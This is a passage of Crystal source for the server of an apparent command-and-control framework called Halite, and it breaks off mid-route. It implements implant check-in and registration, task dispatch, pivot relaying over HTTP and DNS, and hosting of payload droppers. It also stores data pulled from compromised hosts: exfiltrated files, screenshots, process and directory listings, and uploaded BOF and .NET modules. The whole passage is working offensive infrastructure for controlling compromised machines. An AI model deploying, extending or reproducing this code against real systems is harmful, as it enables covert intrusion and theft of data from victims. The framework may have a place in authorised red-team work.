require "kemal"
require "json"
require "./models"
require "./api"

module Halite
  # Result of the transport-agnostic check-in core: a framed wire body
  # (KIND_RESPONSE, or RS_ERROR-only on failure) plus the human-readable
  # message for the transports that stash it (Kemal's 404 re-render).
  # *agent_id* is filled on the success paths (the DNS listener stores it on
  # its reassembly session so it can attribute streamed transfer-progress
  # events to the right implant); error replies leave it nil.
  record CheckinReply, status : Int32, body : Bytes, error : String?,
    agent_id : String? = nil

  # ---------------------------------------------------------- response helpers

  # Writes a JSON response built with JSON::Builder.
  private def self.json(env, status = 200, &)
    env.response.content_type = "application/json"
    env.response.status_code = status
    env.response << JSON.build { |b| yield b }
  end

  private def self.error(env, status : Int, message : String)
    # Stash the message so the custom `error 404` handler can re-render it:
    # Kemal raises its CustomException for any handler that leaves the status
    # at 404, discarding the buffered body and invoking the registered 404
    # handler (whose default is an HTML page).
    env.set("halite_error", message) if status == 404
    json(env, status) do |b|
      b.object { b.field "error", message }
    end
  end

  # Renders an APIResult (api.cr) as the HTTP response. The 404 stash
  # mirrors .error: Kemal's custom 404 handler re-renders any response
  # left at 404, discarding the buffered body.
  private def self.api_write(env, result : APIResult)
    if result.status == 404
      env.set("halite_error", result.body["error"]?.try(&.as_s?) || "not found")
    end
    json(env, result.status) { |b| result.body.to_json(b) }
  end

  private def self.parse_json_body(env) : JSON::Any?
    raw = env.params.raw_body
    return nil if raw.empty?
    JSON.parse(raw)
  rescue JSON::ParseException
    nil
  end

  # Streams a payload's built artifact — the response both the operator
  # download route and the payload-hosting port produce (docs/protocol.md
  # "Payload hosting"): raw bytes, octet-stream, attachment disposition
  # with the operator-chosen name. Returns the 404 message when the
  # artifact file is missing (still building / failed / deleted), nil
  # after a successful write. Public: PayloadHostingHandler (a separate
  # file) streams through the same helper so the two cannot drift.
  def self.write_payload_artifact(context : HTTP::Server::Context, payload : Payload) : String?
    path = Builder.payload_file(payload.id, payload.artifact)
    return "payload file not found (status: #{payload.status})" unless File.file?(path)

    context.response.content_type = "application/octet-stream"
    context.response.headers["Content-Disposition"] =
      %{attachment; filename="#{payload.name}"}
    File.open(path) { |file| IO.copy(file, context.response) }
    nil
  end

  private def self.truncate(text : String, max_bytes : Int32) : String
    return text if text.bytesize <= max_bytes
    bytes = text.to_slice
    # Back off to a UTF-8 character boundary so the slice stays valid.
    end_index = max_bytes
    while end_index > 0 && (bytes[end_index - 1] & 0xC0_u8) == 0x80_u8
      end_index -= 1
    end
    String.new(bytes[0, end_index])
  end

  private def self.query_int(env, name : String, default : Int32) : Int32
    raw = env.params.query[name]?
    return default unless raw
    raw.to_i? || default
  end

  # Public: the listener sockets (ListenerHandler) need it too. Kemal route
  # envs and raw HTTP::Server contexts are the same type.
  def self.client_ip(env) : String?
    address = env.remote_address
    address.is_a?(Socket::IPAddress) ? address.address : nil
  end

  # ------------------------------------------------------------- registration

  def self.register_routes
    register_error_handlers
    register_implant_routes
    register_client_routes
    register_ws_routes
  end

  # Kemal's default 404 handler renders an HTML page, and it hijacks *any*
  # response left at status 404: the buffered body is discarded and the
  # HTML page is written instead (which also ended keep-alive connections).
  # This replacement re-renders the error stashed by .error — as a wire
  # error frame when the request came in on the implant check-in path
  # (see .register_implant_routes) — and falls back to JSON / a generic
  # message for routes that did not match at all.
  private def self.register_error_handlers
    error 404 do |env|
      stored = env.get?("halite_error")
      message = stored.is_a?(String) ? stored : "not found"
      if env.get?("halite_binary").is_a?(Bool)
        env.response.content_type = "application/octet-stream"
        env.response.write Wire.error_frame(message)
        String.new
      else
        env.response.content_type = "application/json"
        JSON.build { |b| b.object { b.field "error", message } }
      end
    end
  end

  # ------------------------------------------------------------------ implant

  private def self.register_implant_routes
    # The main port answers check-ins too — a bypass that keeps working even
    # when a listener is disabled or its socket failed to bind. Listener
    # sockets (see ListenerManager) serve the same path with strict
    # attribution enforced by .process_checkin.
    post "/api/v1/implant/checkin" do |env|
      reply = process_checkin(env.request.headers["X-Agent-Key"]?,
        env.params.raw_body.to_slice, nil, client_ip(env))
      env.response.content_type = "application/octet-stream"
      env.response.status_code = reply.status
      # Kemal's error-404 handler re-renders ANY 404 response (see
      # .register_error_handlers): stash the message plus the binary flag so
      # the check-in's own RS_ERROR frame survives instead of being replaced.
      if reply.status == 404 && reply.error
        env.set("halite_error", reply.error)
        env.set("halite_binary", true)
      else
        # Pin the length (the 404 branch re-renders, so its length is set
        # when the error handler writes): without it Crystal's ResponseWriter
        # falls back to chunked encoding once the body crosses its 32 KiB
        # buffer, and the implant's one-shot HTTP client — which only
        # understands Content-Length — would see the chunk framing in the
        # body and fail the HLT magic check.
        env.response.content_length = reply.body.bytesize.to_i64
      end
      env.response.write reply.body
    end
  end

  # Transport-agnostic check-in core shared by the main port, every listener
  # socket and the DNS transport. *header_key* is the X-Agent-Key header
  # (HTTP transports) or nil (DNS: the key rides in the frame as CI_KEY,
  # which is the fallback below). *listener_id* is nil for main-port traffic
  # (bypass: no attribution, no gating); otherwise the request arrived on
  # that listener's socket and the agent must belong to it — agents created
  # before listeners existed (listener_id NULL) are accepted anywhere.
  # *task_byte_budget* caps the total serialized size of dispatched tasks
  # (DNS: keeps one response inside the transport's chunk caps); overflow
  # tasks stay queued for the next check-in. HTTP passes nil (unlimited).
  # *body* is the raw Halite frame (header + check-in TLV stream); the reply
  # body is always a framed wire response.
  #
  # Beacon->beacon pivot (docs/protocol.md "Pivoting"): *relay_parent* is
  # the id of the agent that relayed this frame through its pivot listener
  # (nil for direct connections). CI_RELAY records in the body carry OTHER
  # implants' complete check-in frames; each is run through this same
  # pipeline recursively and its reply wrapped back as an RS_RELAY record
  # on THIS response. Relay bookkeeping is transient: a child's exchange
  # is one parent check-in, so REL_ID only needs to be unique within the
  # parent's in-flight slots — no server-side relay table.
  def self.process_checkin(header_key : String?, body : Bytes,
                           listener_id : String?, client_ip : String?,
                           task_byte_budget : Int64? = nil,
                           relay_parent : String? = nil) : CheckinReply
    payload = Bytes.empty
    checkin =
      begin
        kind, p = Wire.parse_frame(body)
        payload = p
        unless kind == Wire::KIND_CHECKIN
          raise Wire::Error.new("expected a check-in frame, got kind #{kind}")
        end
        Wire.parse_checkin(payload)
      rescue Wire::Error
        nil
      end
    unless checkin
      message = "invalid wire frame"
      return CheckinReply.new(400, Wire.error_frame(message), message)
    end

    # Relay pre-pass over the same body slice: parse_checkin skips CI_RELAY
    # (0x40) as an unknown tag, so a MIXED check-in — the relaying agent's
    # own records plus relayed child frames — parses unchanged here.
    relays = Wire.parse_relays(payload)

    agent_id = checkin.agent_id
    if agent_id.nil? || agent_id.empty?
      # No identity yet — a server-built payload registers itself here.
      # A relayed registration attributes the fresh agent to the relaying
      # agent (the child's listener gating applies below as usual).
      return register_from_payload(checkin, listener_id, client_ip, relay_parent)
    end

    agent = store.agent(agent_id)
    unless agent
      message = "unknown agent"
      return CheckinReply.new(404, Wire.error_frame(message), message)
    end

    if listener_id
      # Re-read the row: the socket may be mid-close after a disable, and a
      # deleted listener must not keep serving its agents.
      listener = store.listener(listener_id)
      if listener.nil? || !listener.enabled
        message = "listener disabled"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
      if (owned = agent.listener_id) && owned != listener_id
        message = "wrong listener"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
    end

    key = header_key || checkin.key
    unless key == agent.key
      message = "bad agent key"
      return CheckinReply.new(401, Wire.error_frame(message), message)
    end

    # first_seen flips from NULL on the first check-in: that is when the
    # provisioned record gets initialized with the implant's identity.
    # Pivot attribution comes first so the agent_updated broadcast below
    # already carries the parent (docs/protocol.md "Pivoting").
    if (parent = relay_parent) && parent != agent_id &&
       agent.parent_agent_id.nil?
      # Set ONCE: a later direct (or differently relayed) check-in never
      # rewrites it; the self-relay guard keeps a looped frame from
      # attributing an agent to itself.
      store.set_agent_parent(agent_id, parent)
    end
    initialized = !agent.first_seen.nil?
    store.touch_agent(agent_id, client_ip, checkin.os_info)

    unless initialized
      if fresh = store.agent(agent_id)
        hub.broadcast do |b|
          b.object do
            b.field "type", "agent_updated"
            b.field "agent" { fresh.to_json(b) }
          end
        end
      end
    end

    unless checkin.results.empty?
      checkin.results.each do |result|
        ingest_result(agent_id, result)
      end
      # Ingesting a sleep result may have just moved the beacon interval;
      # re-read the row so THIS response carries the fresh values instead
      # of the snapshot loaded at the top of the request (the implant
      # overwrites its local sleep/jitter from every response).
      agent = store.agent(agent_id) || agent
    end

    # Chunked result upload (docs/protocol.md "Chunked result uploads"): a
    # check-in may carry one raw slice of a result record too big for the
    # transport to send whole (a screenshot over DNS, say). Slices
    # reassemble per agent, persisted across server restarts; the completed
    # record is ingested exactly like one from `results`. One upload per
    # agent is in flight:
    #   offset == received  -> append the slice (the normal case)
    #   offset == 0         -> restart the upload from byte zero (this also
    #                          replaces a retained COMPLETED session)
    #   offset <  received  -> duplicate retransmission: ack, do not append
    #   offset >  received  -> gap: ack with the server's `received`, which
    #                          tells the implant where to resume from
    # The completed session is RETAINED (not dropped) until the next upload
    # starts: a retransmitted final slice — its `complete` ack was lost —
    # re-acks completion WITHOUT re-ingesting, so the implant is never forced
    # into a full re-upload of the whole result.
    upload_task_id : Int64? = nil
    upload_received = 0_i64
    upload_complete = false
    if (up = checkin.upload) && up.total > 0 && up.offset >= 0
      state = store.upload_state(agent_id)
      if state.nil? || up.offset == 0_i64 || state.task_id != up.task_id
        # Fresh upload: restart at byte zero, or replace the previous
        # (possibly completed) session for this agent.
        state = Store::UploadState.new(up.task_id, up.total, Bytes.empty)
      end
      already_complete = state.received >= state.total
      if up.offset == state.received && !already_complete
        state.data = state.data + up.data
        store.upload_save(agent_id, state.task_id, state.total, state.data)
      end
      upload_task_id = state.task_id
      upload_received = state.received
      upload_complete = upload_received >= state.total
      if upload_complete && !already_complete
        # This append crossed the total: ingest the reassembled result
        # record exactly once. Retransmissions after this point only
        # re-ack.
        begin
          ingest_result(agent_id, Wire.result_json(state.data))
        rescue Wire::Error
          # Corrupt reassembly: let the operator see the task unfinished
          # rather than looping on a bad upload.
          store.log_event(agent_id, "orphan_result",
            JSON::Any.new({"task_id" => JSON::Any.new(up.task_id)}))
        end
      end
    end

    hub.broadcast do |b|
      b.object do
        b.field "type", "agent_checkin"
        b.field "agent_id", agent_id
        b.field "listener_id", listener_id
        b.field "at", Time.utc.to_rfc3339
      end
    end

    # Webhook hook point (docs/protocol.md "Webhooks"): noisy by design —
    # only webhooks that explicitly list agent_checkin receive it.
    webhooks.emit("agent_checkin", agent_id: agent_id, subject: agent.name,
      detail: JSON::Any.new({
        "agent_id"    => JSON::Any.new(agent_id),
        "listener_id" => JSON::Any.new(listener_id || "main"),
      }))

    tasks = store.dispatch_tasks(agent_id, config.checkin_task_limit, task_byte_budget)
    tasks.each do |task|
      hub.broadcast do |b|
        b.object do
          b.field "type", "task_dispatched"
          b.field "task" { task.to_json(b) }
        end
      end
      # Persistent console transcript (docs/protocol.md "Session state"):
      # the dispatch line a client replaying the session would show.
      store.session_log(agent_id, 1, session_dispatch_line(task))
    end

    ack =
      if upload_task_id
        Wire::UploadAck.new(upload_task_id,
          upload_complete ? Wire::ACK_STATUS_COMPLETE : Wire::ACK_STATUS_RECEIVED,
          upload_received)
      end

    # Pivot relay: run each relayed child frame through THIS pipeline
    # (recursion — a child relaying a grandchild works the same way). The
    # child's key rides in its own frame (CI_KEY), so header_key is nil;
    # client_ip is the relaying connection's (the only one visible); the
    # child's listener attribution falls out of passing *this* listener_id
    # down (gating applies to the nested call too). Any failure inside the
    # nested call — unknown agent, bad key, malformed frame — comes back
    # as an error reply frame and wraps into RS_RELAY exactly like a
    # success: the parent writes it to the child's socket and the parent
    # session carries on.
    relay_replies = [] of Wire::RelayRecord
    relays.each do |relay|
      nested = process_checkin(nil, relay.frame, listener_id, client_ip,
        task_byte_budget, agent_id)
      # nested.body is a COMPLETE response frame (header included) —
      # RS_RELAY's REL_FRAME carries it verbatim.
      relay_replies << Wire::RelayRecord.new(relay.rel_id, nested.body)
    end

    body = Wire.build_response(agent.sleep, agent.jitter, tasks, ack: ack,
      relays: relay_replies)
    CheckinReply.new(200, body, nil, agent_id)
  end

  # First check-in of a server-built payload: the frame carries its payload
  # id (baked in at build time) plus its identity block, and the agent record
  # is created HERE — named after the implant's hostname — with a freshly
  # minted key that rides back as RS_AGENT_ID/RS_KEY (once; the implant keeps
  # it for every later check-in). Every later check-in of the same
  # registration registers a new agent: cloned payloads are new implants.
  # *relay_parent* attributes a registration that arrived relayed through
  # another agent's pivot listener (docs/protocol.md "Pivoting").
  private def self.register_from_payload(checkin : Wire::Checkin, listener_id : String?,
                                         client_ip : String?,
                                         relay_parent : String? = nil) : CheckinReply
    payload_id = checkin.payload_id
    unless payload_id
      message = "agent_id or payload_id is required"
      return CheckinReply.new(400, Wire.error_frame(message), message)
    end

    payload = store.payload(payload_id.to_i64)
    unless payload
      message = "unknown payload"
      return CheckinReply.new(404, Wire.error_frame(message), message)
    end

    if listener_id
      # Same gating as an established agent: the row is re-read (the socket
      # may be mid-close), and a payload attributed to another listener is
      # rejected. Unattributed payloads (listener deleted) fit anywhere.
      listener = store.listener(listener_id)
      unless listener && listener.enabled
        message = "listener disabled"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
      if (owned = payload.listener_id) && owned != listener_id
        message = "wrong listener"
        return CheckinReply.new(403, Wire.error_frame(message), message)
      end
    end

    os_info = checkin.os_info
    hostname = os_info.try(&.as_h?).try(&.["hostname"]?).try(&.as_s?)
    name = hostname ? truncate(hostname.strip, 128) : String.new
    name = "payload-#{payload.id}" if name.empty?

    agent = store.create_agent(name, payload.sleep, payload.jitter, "",
      payload.listener_id, parent_id: relay_parent)
    # Registration *is* the first check-in: initialize the record right away
    # (first_seen, hostname/username/os_info, connection ip).
    store.touch_agent(agent.id, client_ip, os_info)
    store.set_payload_agent(payload.id, agent.id)

    if fresh = store.agent(agent.id)
      hub.broadcast do |b|
        b.object do
          b.field "type", "agent_created"
          b.field "agent" { fresh.to_json(b) }
        end
      end
    end

    # Webhook hook point (docs/protocol.md "Webhooks"): a brand-new implant
    # checked in. No events audit row — the hub broadcast above is the
    # record of it; only webhook *failures* land in the events table.
    webhooks.emit("agent_registered", agent_id: agent.id, subject: name,
      detail: JSON::Any.new({
        "agent_id" => JSON::Any.new(agent.id),
        "name"     => JSON::Any.new(name),
        "ip"       => JSON::Any.new(client_ip || "?"),
      }))

    # The minted key is issued here and never listed again.
    body = Wire.build_response(agent.sleep, agent.jitter, [] of Task,
      issued: {agent.id, agent.key})
    CheckinReply.new(200, body, nil, agent.id)
  end

  # Records one result from a check-in body and broadcasts its completion.
  private def self.ingest_result(agent_id : String, result : JSON::Any) : Nil
    return unless result.as_h?

    task_id = result["task_id"]?.try &.as_i64?
    return unless task_id

    status = result["status"]?.try &.as_s? || "done"
    status = "failed" unless status == "done" || status == "failed"
    exit_code = result["exit_code"]?.try &.as_i?.try &.to_i
    stdout = truncate(result["stdout"]?.try &.as_s? || "", config.max_result_bytes)
    stderr = truncate(result["stderr"]?.try &.as_s? || "", config.max_result_bytes)
    data_b64 = result["data_b64"]?.try &.as_s?
    # A BOF file exfil (CALLBACK_FILE*) names its payload; the download
    # task's name comes from the task's path arg instead (session_record).
    filename = result["filename"]?.try &.as_s?
    if filename
      filename = truncate(filename, 256)
    end

    if pair = store.record_result(task_id, agent_id, status, exit_code, stdout, stderr, data_b64)
      # A sleep task the implant acknowledged changes its beacon interval.
      # Persist it on the agent row, or the next check-in would hand back
      # the old values and the implant would revert (it re-reads sleep and
      # jitter from every response).
      task = pair[:task]
      if task.type == "sleep" && status == "done"
        if args = task.args.as_h?
          seconds = args["seconds"]?.try &.as_i?
          jitter = args["jitter"]?.try &.as_i?
          seconds = seconds.clamp(1, 86_400) if seconds
          jitter = jitter.clamp(0, 100) if jitter
          store.update_agent(agent_id, sleep_sec: seconds, jitter_pct: jitter) if seconds || jitter
        end
      end

      # Persistent session state (docs/protocol.md "Session state"): the
      # console transcript line plus the per-type snapshots (ps / enum_dir /
      # cd) the client replays when it (re)selects this implant.
      session_record(agent_id, task, pair[:result], status, filename)

      store.log_event(agent_id, "task_complete", JSON::Any.new({
        "task_id" => JSON::Any.new(task_id),
        "status"  => JSON::Any.new(status),
      }))
      hub.broadcast do |b|
        b.object do
          b.field "type", "task_complete"
          b.field "task" { pair[:task].to_json(b) }
          b.field "result" { pair[:result].to_json(b) }
        end
      end

      # Webhook hook point (docs/protocol.md "Webhooks"): the audit row
      # above keeps its historical kind ("task_complete" with the status in
      # the payload); the webhook kind is derived from the status, so a
      # failed task fires task_failed instead.
      webhooks.emit(status == "done" ? "task_complete" : "task_failed",
        agent_id: agent_id, subject: store.agent(agent_id).try(&.name),
        detail: JSON::Any.new({
          "task_id"   => JSON::Any.new(task_id),
          "task_type" => JSON::Any.new(task.type),
          "status"    => JSON::Any.new(status),
          "exit_code" => exit_code.nil? ? JSON::Any.new(nil.as(Int64?)) : JSON::Any.new(exit_code.to_i64),
        }))
    else
      # Result for a task that is unknown or already finished.
      store.log_event(agent_id, "orphan_result", JSON::Any.new({
        "task_id" => JSON::Any.new(task_id),
      }))
    end
  end

  # ------------------------------------------------------------ session state

  # JSON.parse without the exception (nil on malformed input).
  private def self.try_parse_json(text : String) : JSON::Any?
    JSON.parse(text)
  rescue JSON::ParseException
    nil
  end

  # The console transcript line for a dispatched task: task id, type and a
  # compact args preview (no args shows just the type).
  private def self.session_dispatch_line(task : Task) : String
    args = task.args.as_h?
    if args && !args.empty?
      "dispatched task ##{task.id} (#{task.type}) #{task.args.to_json}"
    else
      "dispatched task ##{task.id} (#{task.type})"
    end
  end

  # The one-line summary of a completed enum_dir listing for the console
  # transcript (the raw listing itself rides in agent_dir_listings); falls
  # back to the truncated raw stdout when the JSON does not parse.
  private def self.session_enum_dir_summary(stdout : String) : String
    if (parsed = try_parse_json(stdout)) && (obj = parsed.as_h?)
      entries = obj["entries"]?.try &.as_a? || [] of JSON::Any
      path = obj["path"]?.try &.as_s? || ""
      truncated = obj["truncated"]?.try &.as_bool? || false
      return String.build do |io|
        io << "enum_dir: " << entries.size << (entries.size == 1 ? " entry" : " entries")
        io << " at " << path
        io << " (truncated)" if truncated
      end
    end
    truncate(stdout, 512)
  end

  # Records the persistent session state for one ingested result: a console
  # transcript line (the output an operator console would have shown) plus
  # the per-type snapshots — `ps` stdout, enum_dir listings, the cd working
  # directory and the `downloads` table's pulled files (docs/protocol.md
  # "Session state").
  private def self.session_record(agent_id : String, task : Task, result : TaskResult, status : String, filename : String?) : Nil
    text = String.build do |io|
      io << "task ##{task.id} (#{task.type}) " << status << ":\n"
      if task.type == "enum_dir" && status == "done"
        io << session_enum_dir_summary(result.stdout) << "\n"
      else
        io << result.stdout
        io << "\n" unless result.stdout.empty? || result.stdout.ends_with?('\n')
        io << result.stderr
        io << "\n" unless result.stderr.empty? || result.stderr.ends_with?('\n')
      end
      if (code = result.exit_code) && code != 0
        io << "[exit code: #{code}]\n"
      end
    end
    store.session_log(agent_id, 1, text)

    case task.type
    when "ps"
      store.session_log_process(agent_id, task.id, task.created_at, result.stdout) if status == "done"
    when "enum_dir"
      if status == "done"
        # The resolved absolute path the implant reported (falls back to
        # the requested path when the listing JSON does not carry one).
        path = String.new
        if (parsed = try_parse_json(result.stdout)) && (obj = parsed.as_h?)
          path = obj["path"]?.try &.as_s? || String.new
        end
        if path.empty?
          path = task.args.as_h?.try(&.["path"]?.try &.as_s?) || String.new
        end
        store.session_log_listing(agent_id, path, task.id, task.created_at, result.stdout)
      end
    when "cd"
      # Same value the client remembers (the requested path, Cobalt
      # Strike style): the prompt shows what the operator typed.
      if status == "done"
        if (args = task.args.as_h?)
          if (cwd = args["path"]?.try &.as_s?) && !cwd.empty?
            store.session_set_cwd(agent_id, cwd)
          end
        end
      end
    when "download"
      # The pulled file itself: record it in the `downloads` table so the
      # client's Downloads tab serves it without touching
      # task_results.data_b64 (the result row keeps its base64 copy).
      # A re-run or re-reported result refreshes the row (upsert by
      # task_id). The implant omits RES_DATA for an empty file (the
      # result is still 'done'), so a missing payload records as size 0.
      if status == "done"
        bytes = Bytes.empty
        if (b64 = result.data_b64)
          bytes =
            begin
              Base64.decode_string(b64).to_slice
            rescue Base64::Error | ArgumentError
              Bytes.empty # malformed base64: record the download as empty
            end
        end
        path = task.args.as_h?.try(&.["path"]?.try &.as_s?) || String.new
        store.record_download(agent_id, task.id, path, bytes)
      end
    when "bof"
      # A BOF that exfiltrated a file through the CALLBACK_FILE* shims
      # (implant/src/bof.c) reports it as RES_DATA + RES_FILENAME; land it
      # in the `downloads` table exactly like a `download` result (same
      # basename / sha256 / upsert-by-task rules), so the client's
      # Downloads tab serves it with no extra step. A BOF that only
      # printed output has no data_b64 and records nothing.
      if status == "done" && (b64 = result.data_b64)
        bytes =
          begin
            Base64.decode_string(b64).to_slice
          rescue Base64::Error | ArgumentError
            Bytes.empty # malformed base64: record the download as empty
          end
        name = filename
        name = "bof_#{task.id}.bin" if name.nil? || name.empty?
        store.record_download(agent_id, task.id, name, bytes)
      end
    end
  end

  # Records an operator-authentication event (successful login or a failed
  # attempt) in the audit table AND on the hub, so operator clients show
  # user logins live in their Event Log tab. Server-side event: no agent.
  private def self.record_login_event(kind : String, username : String, ip : String?) : Nil
    store.log_event(nil, kind, JSON::Any.new({
      "username" => JSON::Any.new(username),
      "ip"       => JSON::Any.new(ip || "?"),
    }))
    hub.broadcast do |b|
      b.object do
        b.field "type", kind
        b.field "username", username
        b.field "ip", ip || "?"
        b.field "at", Time.utc.to_rfc3339
      end
    end
    # Webhook hook point (docs/protocol.md "Webhooks").
    webhooks.emit(kind, subject: username, detail: JSON::Any.new({
      "username" => JSON::Any.new(username),
      "ip"       => JSON::Any.new(ip || "?"),
    }))
  end

  # ------------------------------------------------------------------ client

  # The HTTP shell over the shared operations in api.cr: parse the body,
  # hand the values over, render the APIResult. One definition per
  # operation, two transports (REST here, MCP in mcp_tools.cr) — they
  # cannot drift.
  private def self.register_client_routes
    get "/api/v1/health" do |env|
      json(env) do |b|
        b.object do
          b.field "status", "ok"
          b.field "version", VERSION
          b.field "ws_clients", hub.size.to_i64
        end
      end
    end

    # No manual agent creation: agents appear when an implant first checks
    # in with a server-built payload (register_from_payload).
    get "/api/v1/agents" do |env|
      api_write(env, Halite.list_agents)
    end

    get "/api/v1/agents/:id" do |env|
      api_write(env, Halite.get_agent(env.params.url["id"]))
    end

    # Persistent per-agent session state (docs/protocol.md "Session state"):
    # the console transcript, the newest `ps` snapshot, every enum_dir
    # listing and the working directory. The client fetches this the first
    # time it selects an implant, so a reload restores the working view.
    get "/api/v1/agents/:id/session" do |env|
      api_write(env, Halite.get_agent_session(env.params.url["id"]))
    end

    patch "/api/v1/agents/:id" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.update_agent(env.params.url["id"], body))
    end

    delete "/api/v1/agents/:id" do |env|
      api_write(env, Halite.delete_agent(env.params.url["id"]))
    end

    get "/api/v1/agents/:id/tasks" do |env|
      api_write(env, Halite.list_agent_tasks(
        env.params.url["id"],
        env.params.query["status"]?,
        query_int(env, "limit", 100),
      ))
    end

    post "/api/v1/agents/:id/tasks" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_agent_task(env.params.url["id"], body))
    end

    get "/api/v1/tasks" do |env|
      api_write(env, Halite.list_tasks(
        env.params.query["agent_id"]?,
        env.params.query["status"]?,
        query_int(env, "limit", 100),
      ))
    end

    get "/api/v1/tasks/:id" do |env|
      api_write(env, Halite.get_task(env.params.url["id"].to_i64?))
    end

    # TimeLoops (docs/protocol.md "TimeLoop").
    post "/api/v1/agents/:id/loops" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_loop(env.params.url["id"], body))
    end

    get "/api/v1/loops" do |env|
      api_write(env, Halite.list_loops(
        env.params.query["agent_id"]?,
        env.params.query["status"]?,
        query_int(env, "limit", 100),
      ))
    end

    # Stops an active loop: no further iterations are enqueued. Iterations
    # already enqueued stay in the task queue and still run (they are
    # ordinary task rows by then).
    delete "/api/v1/loops/:id" do |env|
      api_write(env, Halite.delete_loop(env.params.url["id"].to_i64?))
    end

    # Screenshots gallery: every completed screenshot task for one agent,
    # newest first, with the capture (base64) inline.
    get "/api/v1/screenshots" do |env|
      api_write(env, Halite.list_screenshots(
        env.params.query["agent_id"]?,
        query_int(env, "limit", 200),
      ))
    end

    # ------------------------------------------------------------- downloads

    # Files pulled from implants with the `download` task (docs/protocol.md
    # "Downloads"). The list carries metadata only — raw bytes are fetched
    # via /download (a transport-specific stream, below).
    get "/api/v1/downloads" do |env|
      api_write(env, Halite.list_downloads(
        env.params.query["agent_id"]?,
        query_int(env, "limit", 200),
      ))
    end

    get "/api/v1/downloads/:id" do |env|
      api_write(env, Halite.get_download(env.params.url["id"].to_i64?))
    end

    # Streams the stored file. Auth accepts ?token= (see AuthHandler),
    # same fallback as the payload/bof download.
    get "/api/v1/downloads/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      download = id ? store.download(id) : nil
      next error(env, 404, "download not found") unless download

      bytes = store.download_bytes(download.id)
      next error(env, 404, "download bytes not found") unless bytes

      # The stored filename is a remote-path basename (free-form); only
      # the Content-Disposition value needs the payload-name charset.
      filename = sanitize_payload_name(download.filename, "download-#{download.id}.bin")
      env.response.content_type = "application/octet-stream"
      env.response.headers["Content-Disposition"] =
        %{attachment; filename="#{filename}"}
      env.response.write(bytes)
    end

    # ------------------------------------------------------------- listeners

    get "/api/v1/listeners" do |env|
      api_write(env, Halite.list_listeners)
    end

    post "/api/v1/listeners" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_listener(body))
    end

    get "/api/v1/listeners/:id" do |env|
      api_write(env, Halite.get_listener(env.params.url["id"]))
    end

    patch "/api/v1/listeners/:id" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.update_listener(env.params.url["id"], body))
    end

    delete "/api/v1/listeners/:id" do |env|
      api_write(env, Halite.delete_listener(env.params.url["id"]))
    end

    # One-shot payload generation (the listener-first flow): queues the
    # build in a single call. NO agent is created — the agent record
    # appears when an implant first checks in with the payload.
    post "/api/v1/listeners/:id/payloads" do |env|
      # Parse the body first: an unread request body makes the server close
      # the connection after the response, killing keep-alive for the client.
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_payload(env.params.url["id"], body))
    end

    get "/api/v1/payloads" do |env|
      api_write(env, Halite.list_payloads(
        env.params.query["agent_id"]?,
        query_int(env, "limit", 100),
      ))
    end

    get "/api/v1/payloads/:id" do |env|
      api_write(env, Halite.get_payload(env.params.url["id"].to_i64?))
    end

    # Streams the built artifact (exe, the ps1 dropper with the binary
    # base64-embedded, or the raw pic blob). Auth accepts ?token= (see
    # AuthHandler), so scripts can fetch it without a custom header client.
    # The payload-hosting port serves the same bytes (shared helper).
    get "/api/v1/payloads/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      payload = id ? store.payload(id) : nil
      next error(env, 404, "payload not found") unless payload

      if (err = write_payload_artifact(env, payload))
        next error(env, 404, err)
      end
    end

    delete "/api/v1/payloads/:id" do |env|
      api_write(env, Halite.delete_payload(env.params.url["id"].to_i64?))
    end

    # ---------------------------------------------------------------- bofs

    # Stored COFF object files (docs/protocol.md "BOFs").
    get "/api/v1/bofs" do |env|
      api_write(env, Halite.list_bofs)
    end

    post "/api/v1/bofs" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.upload_bof(body))
    end

    get "/api/v1/bofs/:id" do |env|
      api_write(env, Halite.get_bof(env.params.url["id"].to_i64?))
    end

    # Parsed COFF metadata for the client's info dialog (computed on read).
    get "/api/v1/bofs/:id/info" do |env|
      api_write(env, Halite.get_bof_info(env.params.url["id"].to_i64?))
    end

    # Streams the stored object. Auth accepts ?token= (see AuthHandler),
    # same fallback as the payload download.
    get "/api/v1/bofs/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      bof = id ? store.bof(id) : nil
      next error(env, 404, "bof not found") unless bof

      bytes = store.bof_bytes(bof.id)
      next error(env, 404, "bof bytes not found") unless bytes

      # The stored name is free-form (webhook precedent); only the
      # Content-Disposition value needs the payload-name charset.
      filename = sanitize_payload_name(bof.name, "bof-#{bof.id}.obj")
      env.response.content_type = "application/octet-stream"
      env.response.headers["Content-Disposition"] =
        %{attachment; filename="#{filename}"}
      env.response.write(bytes)
    end

    delete "/api/v1/bofs/:id" do |env|
      api_write(env, Halite.delete_bof(env.params.url["id"].to_i64?))
    end

    # ---------------------------------------------------------------- dotnets

    # Stored .NET executables (docs/protocol.md "Dotnet"). Same surface as
    # the bofs endpoints minus the 1 MiB cap.
    get "/api/v1/dotnets" do |env|
      api_write(env, Halite.list_dotnets)
    end

    post "/api/v1/dotnets" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.upload_dotnet(body))
    end

    get "/api/v1/dotnets/:id" do |env|
      api_write(env, Halite.get_dotnet(env.params.url["id"].to_i64?))
    end

    # Parsed PE metadata for the client's info dialog (computed on read).
    get "/api/v1/dotnets/:id/info" do |env|
      api_write(env, Halite.get_dotnet_info(env.params.url["id"].to_i64?))
    end

    # Streams the stored file. Auth accepts ?token= (see AuthHandler),
    # same fallback as the payload/bof download.
    get "/api/v1/dotnets/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      dotnet = id ? store.dotnet(id) : nil
      next error(env, 404, "dotnet not found") unless dotnet

      bytes = store.dotnet_bytes(dotnet.id)
